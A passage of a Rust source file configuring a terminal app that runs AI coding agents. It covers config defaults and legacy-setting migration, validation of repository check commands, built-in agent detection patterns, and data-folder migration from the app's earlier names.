//! `config.toml`: everything user-facing is configurable here. Every field has a default,
//! so a config file only needs the keys you want to change.

mod salvage;

use crate::brand::APP_COMMAND;
use crate::keys::{self, Action, KeySpec};
use crate::theme::{Theme, ThemeOverrides};
use anyhow::{Context, Result};
pub use maitty_settings::config::{
    AgentDef, BARS_FRAMES, BYPASS_FLAGS, CHECK_TIMEOUT_S_DEFAULT, CURSOR_SHAPES, CheckDef,
    DEFAULT_MODEL_FLAG, DIMS, Detection, HELPERS_AT_ONCE, HELPERS_AT_ONCE_DEFAULT, HELPERS_MAY,
    Icons, Keys, LAYOUT_NAMES,
    LayoutKind, MachineDef, Mcp, NEW_AGENTS, NEW_WHERE, Notify, PADDING_TOP, Permissions, Preset,
    Updates,
    Quick, QuickAgent, Recipe,
    Restore, Rounding, SIDEBAR_TABS, SIZES, SPINNERS, Sessions, Snapshots, Ui, Worktree, same_path,
    size_cells, validate_check, validate_checks, validate_cursor, validate_machines,
    bypass_agents, validate_agents, validate_sessions,
};
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap};
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

pub const EXAMPLE: &str = include_str!("../../../config.example.toml");
pub const CODEX_QUEUED_QUESTION_PATTERN: &str = r"(?m)^[ \t]*\?[ \t]+[1-9][0-9]*[ \t]+questions?[ \t]*$|^[ \t]*enter[ \t]+submit[ \t]+ctrl\+\][ \t]+skip[ \t]+shift\+[^\r\n]*main prompt[ \t]*$";

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Config {
    /// What of the person's config could not be used; the rest stands (`salvage`).
    #[serde(skip)]
    pub problem: Option<String>,
    /// Key that arms command mode, tmux style.
    pub prefix: String,
    /// Teach Claude (when the app starts it) to move itself into a worktree when asked.
    pub teach_agents: bool,
    /// What agents may do through `<app> mcp`.
    pub mcp: Mcp,
    /// Named setups for + New: e.g. a worktree with claude, a dev server and lazygit.
    pub recipes: Vec<Recipe>,
    /// Saved launches: an agent, a model and a prompt, e.g. "commit and push" (Ctrl+Space .).
    pub presets: Vec<Preset>,
    /// Editor for "open in editor" (Files, Changes). Empty: $VISUAL, $EDITOR, then `code`.
    /// Terminal editors (nvim, vim, hx, nano, micro, …) open inside the app beside the agent.
    pub editor: String,
    /// The theme showing now. It follows the slot `appearance` picks (`settle_theme`), so a
    /// theme set by hand is overwritten by that slot once the file has slots.
    pub theme: String,
    /// The theme to show when `appearance` is dark, and when it is light.
    pub theme_dark: String,
    pub theme_light: String,
    /// Which slot shows: "dark" or "light".
    pub appearance: String,
    pub theme_overrides: ThemeOverrides,
    /// Shell for new panes. Default: pwsh (or powershell) on Windows, $SHELL elsewhere.
    pub shell: Option<String>,
    pub shell_args: Vec<String>,
    /// Teach PowerShell panes to report their directory (needed for the sidebar to follow
    /// `cd`; other shells report it on their own).
    pub shell_integration: bool,
    /// Extra environment for every pane.
    pub env: BTreeMap<String, String>,
    /// Scrollback lines kept per pane by the client.
    pub scrollback: usize,
    /// Bytes of output the daemon keeps per pane to replay on reattach.
    pub replay_bytes: usize,
    pub ui: Ui,
    pub restore: Restore,
    /// Starting an agent inside a repo that isn't a workspace yet makes it one.
    pub auto_workspace: bool,
    /// An agent stopped by a plan limit is told "continue" once the limit resets.
    pub auto_continue: bool,
    /// Spend in US dollars that Usage and cost measures the last 30 days' reported cost against;
    /// 0 is no budget. The desktop app keeps its own (`monthlyBudget`), so the two may differ.
    pub monthly_budget: f64,
    /// Minutes without the terminal app (its window unfocused, or no key pressed) after which coming
    /// back shows what each agent did meanwhile; 0 never shows it. The desktop app keeps its own
    /// (`awayAfterMinutes`).
    pub away_after_minutes: u32,
    pub worktree: Worktree,
    /// How a new session starts and whether sessions may start helpers (`[sessions]`).
    pub sessions: Sessions,
    pub quick: Quick,
    pub icons: Icons,
    pub keys: Keys,
    pub detection: Detection,
    pub notify: Notify,
    pub snapshots: Snapshots,
    /// Which agents the app starts without permission prompts (`[permissions.bypass]`, ADR 0005).
    pub permissions: Permissions,
    /// What updates without a click (`[updates]`).
    pub updates: Updates,
    /// Agent definitions merged over the built-ins by `name`.
    pub agents: Vec<AgentDef>,
    /// Drop the built-in agent list and use only `agents`.
    pub agents_replace_defaults: bool,
    /// Commands the app runs when an agent's turn ends in the named project (`[[check]]`).
    pub check: Vec<CheckDef>,
    /// Other computers reached over ssh (`[[machines]]`). Read only from `config.local.toml`.
    pub machines: Vec<MachineDef>,
}

/// An old `[mcp] helpers_at_once` (0 to 16, 0 for no limit) is the one limit now unless
/// `[sessions] helpers_at_once` is set: it becomes the nearest of `HELPERS_AT_ONCE`, and 0 the
/// largest. The file itself is not rewritten.
fn fold_legacy_helpers(value: &mut toml::Table) {
    let sessions_set = value
        .get("sessions")
        .and_then(toml::Value::as_table)
        .is_some_and(|t| t.contains_key("helpers_at_once"));
    let old = value
        .get("mcp")
        .and_then(toml::Value::as_table)
        .and_then(|t| t.get("helpers_at_once"))
        .and_then(toml::Value::as_integer);
    let (false, Some(old)) = (sessions_set, old) else {
        return;
    };
    // Between two choices the smaller one: each helper runs builds and tests of its own.
    let nearest = match old {
        1..=2 => "2",
        3..=6 => "4",
        _ => "8",
    };
    let sessions = value
        .entry("sessions")
        .or_insert_with(|| toml::Value::Table(toml::Table::new()));
    if let Some(t) = sessions.as_table_mut() {
        t.insert(
            "helpers_at_once".into(),
            toml::Value::String(nearest.into()),
        );
    }
}

/// An old `ui.corners` is `ui.rounded` unless the file sets that itself, now that one setting
/// rounds everything: `rounded` is `corners`, anything else (square, flush) is `off`, since
/// round corners are the default now. The file itself is not rewritten.
fn fold_legacy_corners(value: &mut toml::Table) {
    let Some(ui) = value.get_mut("ui").and_then(toml::Value::as_table_mut) else {
        return;
    };
    let Some(corners) = ui.remove("corners") else {
        return;
    };
    if !ui.contains_key("rounded") {
        let rounded = if corners.as_str() == Some("rounded") { "corners" } else { "off" };
        ui.insert("rounded".into(), toml::Value::String(rounded.into()));
    }
}

/// The spec's `ui.reduce_motion` is the inverse of `ui.motion`: read it as that unless the
/// file sets `motion` itself. The file itself is not rewritten.
fn fold_reduce_motion(value: &mut toml::Table) {
    let Some(ui) = value.get_mut("ui").and_then(toml::Value::as_table_mut) else {
        return;
    };
    let reduce = ui.remove("reduce_motion");
    if !ui.contains_key("motion")
        && let Some(reduce) = reduce.as_ref().and_then(toml::Value::as_bool)
    {
        ui.insert("motion".into(), toml::Value::Boolean(!reduce));
    }
}

/// The file a repository names its own checks in, relative to its root.
pub const REPO_CHECKS_FILE: &str = concat!(".", env!("APP_COMMAND"), "/checks.toml");
/// The repo's checks file in `worktree`: the current name, else one under a name the app had
/// before if that is there.
pub fn repo_checks_path(worktree: &Path) -> PathBuf {
    let new = worktree.join(REPO_CHECKS_FILE);
    if new.exists() {
        return new;
    }
    crate::brand::previous()
        .map(|p| worktree.join(format!(".{p}/checks.toml")))
        .find(|old| old.exists())
        .unwrap_or(new)
}

/// The checks in a repository's `.<app>/checks.toml`, refused as a whole when any is unusable,
/// two share a name, or the file has a key the app doesn't know. Their `project` is left empty.
pub fn parse_repo_checks(text: &str) -> Result<Vec<CheckDef>> {
    /// `.<app>/checks.toml`: checks a repository ships. No `project`: it is the repo.
    #[derive(Deserialize)]
    #[serde(deny_unknown_fields)]
    struct RepoChecks {
        #[serde(default)]
        check: Vec<RepoCheck>,
    }
    #[derive(Deserialize)]
    #[serde(deny_unknown_fields)]
    struct RepoCheck {
        name: Option<String>,
        #[serde(default)]
        command: String,
        #[serde(default = "timeout_default")]
        timeout_s: u64,
    }
    fn timeout_default() -> u64 {
        CHECK_TIMEOUT_S_DEFAULT
    }
    let file: RepoChecks =
        toml::from_str(text).with_context(|| format!("reading {REPO_CHECKS_FILE}"))?;
    let checks: Vec<CheckDef> = file
        .check
        .into_iter()
        .map(|c| CheckDef {
            project: PathBuf::new(),
            name: c.name,
            command: c.command,
            timeout_s: c.timeout_s,
        })
        .collect();
    for (i, c) in checks.iter().enumerate() {
        let n = i + 1;
        validate_check(n, c, REPO_CHECKS_FILE)?;
        // You approve what you read: a line break or other control character could hide part
        // of the command from the approval modal.
        anyhow::ensure!(
            !c.command
                .chars()
                .chain(c.name().chars())
                .any(char::is_control),
            "[[check]] #{n} ({REPO_CHECKS_FILE}): a `command` or `name` may not hold a line break, tab or other control character"
        );
        anyhow::ensure!(
            !checks[..i]
                .iter()
                .any(|o| o.name().eq_ignore_ascii_case(c.name())),
            "[[check]] #{n} ({REPO_CHECKS_FILE}): another check is named `{}`; give each a different `name`",
            c.name()
        );
    }
    Ok(checks)
}

/// Shells, by their program name.
const SHELL_PROGRAMS: &[&str] = &[
    "pwsh",
    "powershell",
    "cmd",
    "bash",
    "zsh",
    "fish",
    "nu",
    "sh",
    "dash",
    "elvish",
    "xonsh",
];

/// Whether `program` (a name or a file name, any case, `.exe` or not) is a shell.
pub fn is_shell(program: &str) -> bool {
    let name = program.to_lowercase();
    SHELL_PROGRAMS.contains(&name.strip_suffix(".exe").unwrap_or(&name))
}

/// Programs that run an agent's script rather than being the agent: they can't name it.
const INTERPRETERS: &[&str] = &[
    "node", "nodejs", "bun", "deno", "python", "python3", "py", "ruby", "java", "uv", "uvx", "npx",
    "pnpm", "tsx", "ts-node",
];

/// What the app learns from a program you say is an agent: matched by its name, or (run by
/// node, python, …) by its package or script. The usual screen signs of a working agent;
/// None when there's nothing to go on (a shell, no script).
pub fn agent_from_command(program: &str, args: &[String]) -> Option<AgentDef> {
    let program = program.to_lowercase();
    if program.is_empty() || is_shell(&program) {
        return None;
    }
    let (name, process, cmdline) = if INTERPRETERS.contains(&program.as_str()) {
        let script = args
            .iter()
            .skip(1)
            .find(|a| !a.starts_with('-') && !["run", "x", "exec", "dlx"].contains(&a.as_str()))?;
        let path = script.replace('\\', "/");
        let name = match path.split_once("node_modules/") {
            // An npm package: its name (the part after a scope).
            Some((_, rest)) => {
                let mut parts = rest.split('/');
                let first = parts.next().unwrap_or_default();
                if first.starts_with('@') {
                    parts.next().unwrap_or(first)
                } else {
                    first
                }
                .to_string()
            }
            None => {
                let file = path.rsplit('/').next().unwrap_or(&path);
                let stem = file.rsplit_once('.').map_or(file, |(s, _)| s);
                // cli.js, main.py, index.ts: the folder says more.
                if ["cli", "main", "index", "__main__", "app", "run"].contains(&stem) {
                    path.rsplit('/')
                        .nth(1)
                        .filter(|d| !d.is_empty() && *d != "dist" && *d != "bin")
                        .unwrap_or(stem)
                        .to_string()
                } else {
                    stem.to_string()
                }
            }
        };
        (name.clone(), Vec::new(), vec![name])
    } else {
        (program.clone(), vec![program.clone()], Vec::new())
    };
    Some(AgentDef {
        name,
        process,
        cmdline,
        working_patterns: [
            r"esc to interrupt",
            r"esc to cancel",
            r"ctrl\+c to (stop|interrupt|cancel)",
        ]
        .map(String::from)
        .to_vec(),
        blocked_patterns: [r"Do you want to", r"\(y/n\)", r"\[y/N\]"]
            .map(String::from)
            .to_vec(),
        resume: None,
        resume_last: None,
        enabled: None,
        bypass_flag: None,
        ..AgentDef::default()
    })
}

/// Add an agent to config.toml (`[[agents]]`), replacing one of the same name; the rest of
/// the file stays as it is.
pub fn add_agent(def: &AgentDef) -> Result<()> {
    add_agent_to(&config_path(), def)
}

/// Edits to config.toml from this process go one at a time, so two of them never read the same
/// text and then each write over the other. Another process (the terminal app's own writes)
/// can still interleave, but every write swaps the whole file in atomically, so the file is
/// never half-written; only the later of two simultaneous edits can lose the earlier one.
static CONFIG_EDIT: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// Change config.toml through `edit`, keeping the rest of the file (comments included).
pub fn edit_config(edit: impl FnOnce(&mut toml_edit::DocumentMut) -> Result<()>) -> Result<()> {
    edit_config_at(&config_path(), edit)
}

/// [`edit_config`] on `file`. A missing file is created; one with a syntax error is left alone.
pub fn edit_config_at(
    file: &Path,
    edit: impl FnOnce(&mut toml_edit::DocumentMut) -> Result<()>,
) -> Result<()> {
    let _one_at_a_time = CONFIG_EDIT.lock().unwrap_or_else(|e| e.into_inner());
    let text = match std::fs::read_to_string(file) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(e) => return Err(e).context("reading config"),
    };
    let mut doc: toml_edit::DocumentMut = text
        .parse()
        .context("config.toml has a syntax error; fix it first")?;
    edit(&mut doc)?;
    write_atomic(file, doc.to_string()).context("writing config")?;
    Ok(())
}

fn add_agent_to(file: &std::path::Path, def: &AgentDef) -> Result<()> {
    let text = match std::fs::read_to_string(file) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        Err(e) => return Err(e).context("reading config"),
    };
    let mut doc: toml_edit::DocumentMut = text
        .parse()
        .context("config.toml has a syntax error; fix it first")?;
    if !doc.contains_key("agents") {
        doc.insert(
            "agents",
            toml_edit::Item::ArrayOfTables(toml_edit::ArrayOfTables::new()),
        );
    }
    let agents = doc["agents"]
        .as_array_of_tables_mut()
        .context("`agents` in config.toml isn't a list of [[agents]]")?;
    agents.retain(|t| t.get("name").and_then(|n| n.as_str()) != Some(def.name.as_str()));
    let list = |xs: &[String]| {
        toml_edit::value(xs.iter().map(String::as_str).collect::<toml_edit::Array>())
    };
    let mut t = toml_edit::Table::new();
    t.insert("name", toml_edit::value(def.name.as_str()));
    if !def.process.is_empty() {
        t.insert("process", list(&def.process));
    }
    if !def.cmdline.is_empty() {
        t.insert("cmdline", list(&def.cmdline));
    }
    t.insert("working_patterns", list(&def.working_patterns));
    t.insert("blocked_patterns", list(&def.blocked_patterns));
    // At the end of the file, after what's there.
    t.set_position(isize::MAX);
    agents.push(t);
    write_atomic(file, doc.to_string()).context("writing config")?;
    Ok(())
}

impl Default for Config {
    fn default() -> Self {
        Config {
            problem: None,
            prefix: DEFAULT_PREFIX.into(),
            editor: String::new(),
            teach_agents: true,
            mcp: Mcp::default(),
            recipes: Vec::new(),
            presets: Vec::new(),
            theme: crate::theme::DEFAULT.into(),
            theme_dark: crate::theme::DEFAULT.into(),
            theme_light: crate::theme::DEFAULT_LIGHT.into(),
            appearance: "dark".into(),
            theme_overrides: ThemeOverrides::default(),
            shell: None,
            shell_args: Vec::new(),
            shell_integration: true,
            env: BTreeMap::new(),
            scrollback: 10_000,
            replay_bytes: 2 * 1024 * 1024,
            ui: Ui::default(),
            restore: Restore::default(),
            auto_workspace: false,
            auto_continue: true,
            monthly_budget: 0.0,
            away_after_minutes: DEFAULT_AWAY_AFTER_MINUTES,
            worktree: Worktree::default(),
            sessions: Sessions::default(),
            quick: Quick::default(),
            icons: Icons::default(),
            keys: Keys::default(),
            detection: Detection::default(),
            notify: Notify::default(),
            snapshots: Snapshots::default(),
            agents: Vec::new(),
            permissions: Permissions::default(),
            updates: Updates::default(),
            agents_replace_defaults: false,
            check: Vec::new(),
            machines: Vec::new(),
        }
    }
}

pub const BARS_ASCII: &[&str] = &[". ", "o ", "O ", "o "];
pub const MAX_SPINNER_FRAMES: usize = 64;

pub fn spinner_name(frames: &[String]) -> &'static str {
    SPINNERS
        .iter()
        .find(|(_, preset)| frames == *preset)
        .map_or("Custom", |(name, _)| name)
}

/// One column, or two when every character is Braille: the 3-bar spinner needs two cells, and
/// Braille is the one block every terminal draws one cell wide each.
fn fits_cells(frame: &str) -> bool {
    use unicode_width::UnicodeWidthStr;
    match frame.width() {
        1 => true,
        2 => frame
            .chars()
            .all(|c| ('\u{2800}'..='\u{28ff}').contains(&c)),
        _ => false,
    }
}

pub fn validate_spinner(frames: &[String]) -> Result<()> {
    anyhow::ensure!(
        frames.len() <= MAX_SPINNER_FRAMES,
        "a working spinner can have at most {MAX_SPINNER_FRAMES} frames"
    );
    anyhow::ensure!(
        frames.iter().all(|frame| !frame.trim().is_empty()
            && !frame.chars().any(char::is_control)
            && fits_cells(frame)),
        "each spinner frame must fit one terminal column (two for Braille) and contain no control characters"
    );
    Ok(())
}

#[cfg(test)]
mod spinner_tests {
    use super::*;

    #[test]
    fn presets_and_custom_frames_are_safe_one_or_two_cell_indicators() {
        use unicode_width::UnicodeWidthStr;
        for (name, frames) in SPINNERS {
            let frames = frames
                .iter()
                .map(|frame| (*frame).into())
                .collect::<Vec<_>>();
            validate_spinner(&frames).unwrap();
            assert_eq!(spinner_name(&frames), *name);
        }
        assert!(BARS_ASCII.iter().all(|f| f.is_ascii() && f.width() == 2));
        for frames in [
            vec!["".into()],
            vec![" ".into()],
            vec!["🌈".into()],
            vec!["\x1b[31m".into()],
            vec!["a".into(); MAX_SPINNER_FRAMES + 1],
            vec!["ab".into()],
            vec!["⣰a".into()],
            vec!["⣰⡄⣰".into()],
        ] {
            assert!(validate_spinner(&frames).is_err(), "{frames:?}");
        }
    }
}

/// The "done" icon before it became a green dot.
const OLD_DONE_ICON: &str = "✓";
/// The shell icon before it became a terminal.
const OLD_SHELL_ICON: &str = "›";

fn agent(
    name: &str,
    process: &[&str],
    cmdline: &[&str],
    working: &[&str],
    blocked: &[&str],
) -> AgentDef {
    let v = |xs: &[&str]| xs.iter().map(|s| s.to_string()).collect();
    AgentDef {
        name: name.into(),
        process: v(process),
        cmdline: v(cmdline),
        working_patterns: v(working),
        blocked_patterns: v(blocked),
        resume: None,
        resume_last: None,
        enabled: None,
        bypass_flag: None,
        ..AgentDef::default()
    }
}

fn resumable(mut a: AgentDef, resume: &str, last: &str) -> AgentDef {
    a.resume = Some(resume.into());
    a.resume_last = Some(last.into());
    a
}

/// A built-in or configured agent kind, named plainly (letters, digits, - _ .).
fn known_agent(cfg: &Config, name: &str) -> bool {
    !name.is_empty()
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_.".contains(c))
        && cfg.agent_defs().iter().any(|d| d.name == name)
}

pub fn builtin_agents() -> Vec<AgentDef> {
    let mut defs = vec![
        resumable(
            agent(
                "claude",
                &["claude", "claude-code"],
                &["@anthropic-ai/claude-code", "claude-code/cli"],
                // "esc to interrupt", or the spinner line: "Misting… (5s · ↓ 219 tokens)".
                &[r"esc to interrupt", r"…\s*\(\d+[smh][^)]*tokens"],
                &[
                    r"Do you want to (proceed|make this edit|create|run|allow)",
                    r"❯ 1\. Yes",
                    r"Would you like to proceed",
                    r"Do you trust the files",
                    // Its question and permission dialogs.
                    r"Enter to select",
                    r"Esc to cancel",
                ],
            ),
            "claude --resume {session}",
            "claude --continue",
        ),
        resumable(
            agent(
                "codex",
                &["codex"],
                &["@openai/codex"],
                // Finished answers can discuss the shortcut; only a complete activity row counts.
                &[
                    r"(?m)^[ \t]*(?:•[ \t]*)?[^()\r\n]+ \((?:\d+[smh][^()\r\n]*[•·-][ \t]*)?esc to interrupt[^()\r\n]*\)(?:[ \t]+[·•][ \t]+[^\r\n]*)?[ \t]*$",
                ],
                &[
                    r"Allow command\?",
                    r"Would you like to (run|make|apply)",
                    r"approve this",
                    r"Trust this folder\?",
                    r"› 1\. Yes",
                ],
            ),
            "codex resume {session}",
            "codex resume --last",
        ),
        agent(
            "gemini",
            &["gemini"],
            &["@google/gemini-cli"],
            &[r"esc to cancel"],
            &[r"Allow execution", r"Apply this change\?"],
        ),
        resumable(
            agent(
                "opencode",
                &["opencode", "opencode2", "open-code"],
                &["opencode-ai"],
                &[r"esc interrupt"],
                &[r"Permission required"],
            ),
            "opencode --session {session}",
            "opencode --continue",
        ),
        agent(
            "cursor",
            &["cursor-agent"],
            &[],
            &[r"ctrl\+c to stop"],
            &[r"Run this command\?"],
        ),
        resumable(
            agent(
                "copilot",
                &["copilot", "github-copilot", "ghcs"],
                &["@github/copilot"],
                &[r"esc to cancel"],
                &[r"Do you want to"],
            ),
            "copilot --resume {session}",
            "copilot --continue",
        ),
        agent(
            "amp",
            &["amp", "amp-local"],
            &["@sourcegraph/amp"],
            &[r"esc to cancel"],
            &[r"Allow\?"],
        ),
        agent(
            "qwen",
            &["qwen", "qwen-code"],
            &["@qwen-code/qwen-code"],
            &[r"esc to cancel"],
            &[r"Allow execution"],
        ),
        agent(
            "aider",
            &["aider"],
            &["aider-chat", "\\aider", "/aider"],
            &[],
            &[r"\(Y\)es/\(N\)o"],
        ),
        agent("goose", &["goose"], &[], &[], &[]),
        agent("crush", &["crush"], &[], &[], &[]),
        agent("droid", &["droid"], &[], &[], &[]),
        agent(
            "pi",
            &["pi"],
            &[
                "@mariozechner/pi-coding-agent",
                "@earendil-works/pi-coding-agent",
            ],
            &[],
            &[],
        ),
        agent("kiro", &["kiro-cli", "kiro", "q"], &[], &[], &[]),
        agent(
            "grok",
            &["grok", "grok-build"],
            &["@vibe-kit/grok-cli", "grok-cli"],
            &[r"esc to interrupt"],
            &[r"Do you want to"],
        ),
        agent("auggie", &["auggie"], &["@augmentcode/auggie"], &[], &[]),
        agent(
            "kimi",
            &["kimi", "kimi-code"],
            &["kimi-cli", "@moonshot-ai/kimi-code"],
            &[],
            &[],
        ),
        // The DeepSeek harness (dsh-TUI), whatever alias starts it.
        agent(
            "deepseek",
            &["dsh", "dsh-tui", "deepseek"],
            &["@deepseek-ai/dsh", "dsh-tui", "deepseek-harness"],
            &[r"esc to interrupt", r"esc to cancel"],
            &[r"Do you want to", r"\(y/n\)"],
        ),
        agent("devin", &["devin", "devin-cli"], &[], &[], &[]),
        agent(
            "agy",
            &["agy", "antigravity", "antigravity-cli"],
            &[],
            &[],
            &[],
        ),
        agent(
            "cline",
            &["cline", ".cline"],
            &["@cline/cli", "/cline/bin/"],
            &[],
            &[],
        ),
        agent("omp", &["omp"], &["@oh-my-pi/pi-coding-agent"], &[], &[]),
        agent(
            "mastracode",
            &["mastracode", "mastra-code"],
            &["mastracode/dist/cli"],
            &[],
            &[],
        ),
        agent(
            "hermes",
            &["hermes", "hermes-agent"],
            &["hermes_cli/main.py", "/bin/hermes", "/bin/hermes-agent"],
            &[],
            &[],
        ),
        agent("kilo", &["kilo", "kilo-code"], &["@kilocode/cli"], &[], &[]),
        agent(
            "qodercli",
            &["qodercli", "qoderclicn", "qoder", "qodercn"],
            &[],
            &[],
            &[],
        ),
        agent(
            "letta",
            &["letta", "letta-code"],
            &["@letta-ai/letta-code"],
            &[],
            &[],
        ),
        agent("maki", &["maki"], &[], &[], &[]),
        agent("muse", &["muse", "muse-code", "muse-cli"], &[], &[], &[]),
    ];
    for def in &mut defs {
        def.bypass_flag = BYPASS_FLAGS
            .iter()
            .find(|(name, _)| *name == def.name)
            .map(|(_, flag)| flag.to_string());
    }
    defs
}

pub fn config_path() -> PathBuf {
    if let Ok(p) = maitty_shared::brand::env_var("CONFIG") {
        return PathBuf::from(p);
    }
    if cfg!(windows)
        && let Some(d) = directories::BaseDirs::new()
    {
        return d.config_dir().join(env!("APP_COMMAND")).join("config.toml");
    }
    // XDG-style on macOS too: that's where terminal people look.
    let base = std::env::var_os("XDG_CONFIG_HOME")
        .map(PathBuf::from)
        .or_else(|| directories::BaseDirs::new().map(|d| d.home_dir().join(".config")))
        .unwrap_or_else(|| PathBuf::from("."));
    base.join(env!("APP_COMMAND")).join("config.toml")
}

pub fn codex_config_dir() -> PathBuf {
    std::env::var_os("CODEX_HOME")
        .map(PathBuf::from)
        .unwrap_or_else(|| {
            directories::BaseDirs::new()
                .map(|dirs| dirs.home_dir().join(".codex"))
                .unwrap_or_default()
        })
}

pub use maitty_machines::{Staged, read_state, replace, write_atomic};

const DATA_DIR_ENV: &str = concat!(env!("APP_ENV"), "_DATA_DIR");

struct DataDirectory {
    path: PathBuf,
    overridden: bool,
}

static DATA_DIRECTORY: OnceLock<DataDirectory> = OnceLock::new();

/// Call before migration, logging or state access, while startup is single-threaded.
pub fn initialize_data_dir() -> Result<()> {
    if DATA_DIRECTORY.get().is_some() {
        return Ok(());
    }
    let directory = resolve_data_directory(maitty_shared::brand::env_var_os("DATA_DIR"))?;
    DATA_DIRECTORY.get_or_init(|| directory);
    Ok(())
}

fn resolve_data_directory(value: Option<std::ffi::OsString>) -> Result<DataDirectory> {
    let Some(value) = value else {
        return Ok(DataDirectory {
            path: default_data_dir(),
            overridden: false,
        });
    };
    let path = PathBuf::from(value);
    anyhow::ensure!(
        path.is_absolute(),
        "{DATA_DIR_ENV} must be a nonempty absolute directory path"
    );
    match std::fs::metadata(&path) {
        Ok(metadata) => anyhow::ensure!(metadata.is_dir(), "{DATA_DIR_ENV} must name a directory"),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
        Err(error) => return Err(error).with_context(|| format!("validating {DATA_DIR_ENV}")),
    }
    Ok(DataDirectory {
        path,
        overridden: true,
    })
}

pub fn data_dir() -> PathBuf {
    // Unit tests that construct services directly do not run the startup entry point.
    DATA_DIRECTORY
        .get()
        .map(|directory| directory.path.clone())
        .unwrap_or_else(default_data_dir)
}

fn default_data_dir() -> PathBuf {
    directories::ProjectDirs::from("", "", env!("APP_COMMAND"))
        .map(|d| d.data_local_dir().to_path_buf())
        .unwrap_or_else(std::env::temp_dir)
}

/// Lay `over` on top of `base`: tables merge key by key, anything else is replaced.
fn merge(base: &mut toml::Table, over: toml::Table) {
    for (k, v) in over {
        match (base.get_mut(&k), v) {
            (Some(toml::Value::Table(b)), toml::Value::Table(o)) => merge(b, o),
            (_, v) => {
                base.insert(k, v);
            }
        }
    }
}

/// Left in the data folder once the move is done, so it happens only once.
const MIGRATED: &str = "migrated-from";

/// The app had other names before (`brand::previous`): bring the newest one's config (with
/// hydra's default theme moved to the new one) and its data (saved sessions, pane history, UI
/// state) over once. The old folders are left in place.
pub fn migrate_old_names() {
    if DATA_DIRECTORY
        .get()
        .is_some_and(|directory| directory.overridden)
        || maitty_shared::brand::env_var_os("CONFIG").is_some()
    {
        return;
    }
    let new_cfg = config_path();
    let new_dir = new_cfg.parent().map(Path::to_path_buf);
    let new_data = data_dir();
    if new_data.join(MIGRATED).exists() {
        return;
    }
    // The names the app had before, newest first: the first found is brought over.
    for old in crate::brand::previous() {
        let old_cfg_dir = new_dir
            .as_ref()
            .and_then(|d| d.parent())
            .map(|d| d.join(old));
        let old_data =
            directories::ProjectDirs::from("", "", old).map(|d| d.data_local_dir().to_path_buf());
        let has_cfg = old_cfg_dir
            .as_ref()
            .is_some_and(|d| d.join("config.toml").exists());
        let has_data = old_data.as_ref().is_some_and(|d| d.is_dir());
        if !has_cfg && !has_data {
            continue;
        }
        let cfg = old_cfg_dir
            .filter(|_| !new_cfg.exists())
            .zip(new_dir.clone());
        stop_previous_daemon(old);
        bring_over(old, cfg, old_data.as_deref(), &new_data);
        tracing::info!("brought {old}'s config and data over");
        return;
    }
}

/// A daemon still running under the old name holds the sessions: it is asked to stop first, so it saves them and
/// the copy brought over is current; the new name's daemon then restores them with their agents resumed. Without
/// this the old one would keep running unseen while the new one restored the same agents a second time.
fn stop_previous_daemon(old: &str) {
    let stopped = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .map_err(anyhow::Error::from)
        .and_then(|rt| rt.block_on(crate::ipc::stop_previous_daemon(old)));
    match stopped {
        Ok(true) => tracing::info!("stopped the {old} service; its sessions come back under the new name"),
        Ok(false) => {}
        Err(e) => tracing::warn!("{e:#}"),
    }
}

/// Copy an old install's config folder (`cfg`: from, to) and data folder over, the old
/// default theme moved to the new one, and leave the marker.
fn bring_over(
    old: &str,
    cfg: Option<(PathBuf, PathBuf)>,
    old_data: Option<&Path>,
    new_data: &Path,
) {
    if let Some((from, to)) = cfg {
        copy_renamed(&from, &to, old);
        for name in ["config.toml", "config.local.toml"] {
            let f = to.join(name);
            if let Ok(text) = std::fs::read_to_string(&f) {
                let moved = text
                    .replace(
                        "theme = \"hydra\"",
                        &format!("theme = \"{}\"", crate::theme::DEFAULT),
                    )
                    .replace(
                        "theme = \"drover\"",
                        &format!("theme = \"{}\"", crate::theme::DEFAULT),
                    );
                let _ = std::fs::write(&f, moved);
            }
        }
    }
    if let Some(from) = old_data {
        copy_renamed(from, new_data, old);
    }
    let _ = std::fs::create_dir_all(new_data);
    let _ = std::fs::write(new_data.join(MIGRATED), old);
}

/// Copy a folder's contents into `to`, files named after the old app (`hydra-ui.json`) taking
/// the new name. What's already there is kept; a running server's pid and socket files aren't
/// copied (they belong to the old one).
fn copy_renamed(from: &Path, to: &Path, old: &str) {
    let Ok(entries) = std::fs::read_dir(from) else {
        return;
    };
    let _ = std::fs::create_dir_all(to);
    for e in entries.flatten() {
        let name = e.file_name().to_string_lossy().into_owned();
        if name.ends_with(".pid") || name.ends_with(".sock") || name == "daemon.log" {
            continue;
        }
        let renamed = match name.strip_prefix(&format!("{old}-")) {
            Some(rest) => format!("{APP_COMMAND}-{rest}"),
            None => name,
        };
        let dest = to.join(renamed);
        let path = e.path();
        if path.is_dir() {
            copy_renamed(&path, &dest, old);
        } else if !dest.exists() {
            let _ = std::fs::copy(&path, &dest);
        }
    }
}

/// The two values `appearance` takes.
pub const APPEARANCES: &[&str] = &["dark", "light"];

/// The largest monthly budget taken, the desktop's own limit: a typo of extra digits is refused
/// rather than kept.
pub const MONTHLY_BUDGET_MAX: f64 = 1_000_000.0;

/// How long away counts as away by default: long enough that a coffee is not, short enough that a
/// meeting is.
pub const DEFAULT_AWAY_AFTER_MINUTES: u32 = 15;

fn validate_monthly_budget(budget: f64) -> Result<()> {
    if budget.is_finite() && (0.0..=MONTHLY_BUDGET_MAX).contains(&budget) {
        Ok(())
    } else {
        anyhow::bail!("monthly_budget must be an amount in US dollars from 0 (no budget) to 1000000, not {budget}")
    }
}

fn validate_appearance(appearance: &str) -> Result<()> {
    if APPEARANCES.contains(&appearance) {
        Ok(())
    } else {
        anyhow::bail!("appearance must be dark or light, not {appearance:?}")
    }
}

/// The app's own themes were once named after it ("seshi-night", ADR 0008), and the first set
/// gave way to Night and Day: an old choice moves to the one of the same lightness.
fn retired_theme(theme: &str) -> Option<&'static str> {
